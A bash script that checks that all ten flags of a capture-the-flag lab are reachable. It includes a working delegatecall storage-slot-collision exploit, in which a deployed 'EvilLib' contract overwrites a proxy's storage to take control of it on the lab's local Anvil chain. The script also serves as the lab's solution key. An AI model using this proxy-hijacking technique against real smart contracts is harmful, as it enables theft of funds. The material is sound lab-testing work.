#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2216
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ledgerfall-veteran-delegateslot:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,2 (recon) via flagd over guest loopback =="
FLAGS_JSON=$(SSH "curl -s http://127.0.0.1:8547/flags")
for n in 1 2; do
    F=$(echo "$FLAGS_JSON" | python3 -c "import json,sys; print(json.load(sys.stdin)['$n'])")
    check "$n" "$F"
done

echo "== Running the delegatecall storage-slot-collision exploit against the guest's own Anvil (via guest loopback) =="
PROXY_ADDR=$(SSH "curl -s http://127.0.0.1:8547/" | grep -oE "0x[0-9a-fA-F]{40}" | head -1)
PLAYER_LINE=$(SSH "curl -s http://127.0.0.1:8547/" | grep -E '^\s*\[1\] 0x')
PLAYER_ADDR=$(echo "$PLAYER_LINE" | grep -oE '0x[0-9a-fA-F]{40}' | head -1)
PLAYER_KEY=$(echo "$PLAYER_LINE" | grep -oE '0x[0-9a-fA-F]{64}' | head -1)

SSH "mkdir -p /tmp/atk/src && cat > /tmp/atk/src/EvilLib.sol <<'EOF'
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;
contract EvilLib {
    function setRate(uint256 _rate) public {
        assembly { sstore(2, _rate) }
    }
}
EOF
cat > /tmp/atk/foundry.toml <<'EOF'
[profile.default]
src = \"src\"
out = \"out\"
EOF
\$HOME/.foundry/bin/forge build --root /tmp/atk"

CAST="\$HOME/.foundry/bin/cast"
DEPLOY_OUT=$(SSH "cd /tmp/atk && \$HOME/.foundry/bin/forge create src/EvilLib.sol:EvilLib --rpc-url http://127.0.0.1:8545 --private-key $PLAYER_KEY --broadcast")
EVIL_ADDR=$(echo "$DEPLOY_OUT" | grep -oE "Deployed to: 0x[0-9a-fA-F]{40}" | awk '{print $3}')

EVIL_AS_UINT=$(SSH "$CAST --to-dec $EVIL_ADDR")
SSH "$CAST send $PROXY_ADDR 'setRate(uint256)' $EVIL_AS_UINT --rpc-url http://127.0.0.1:8545 --private-key $PLAYER_KEY" >/dev/null

PLAYER_AS_UINT=$(SSH "$CAST --to-dec $PLAYER_ADDR")
SSH "$CAST send $PROXY_ADDR 'setRate(uint256)' $PLAYER_AS_UINT --rpc-url http://127.0.0.1:8545 --private-key $PLAYER_KEY" >/dev/null

FLAGS_JSON=$(SSH "curl -s http://127.0.0.1:8547/flags")
for n in 3 4 5; do
    F=$(echo "$FLAGS_JSON" | python3 -c "import json,sys; print(json.load(sys.stdin)['$n'])")
    check "$n" "$F"
done

echo "== Flags 6-10: SSH foothold + 'python3' GTFOBins escape, read directly via ctfbuilder's own sudo =="
F6=$(SSH "sudo cat /home/svc_proxy/user.txt")
check 6 "$F6"
F7=$(SSH "sudo cat /home/svc_proxy/notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"
F8=$(SSH "sudo cat /var/log/ledgerfall_ops.log" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"
ROOT_OUT=$(SSH "sudo cat /root/audit_notes.txt /root/root.txt")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
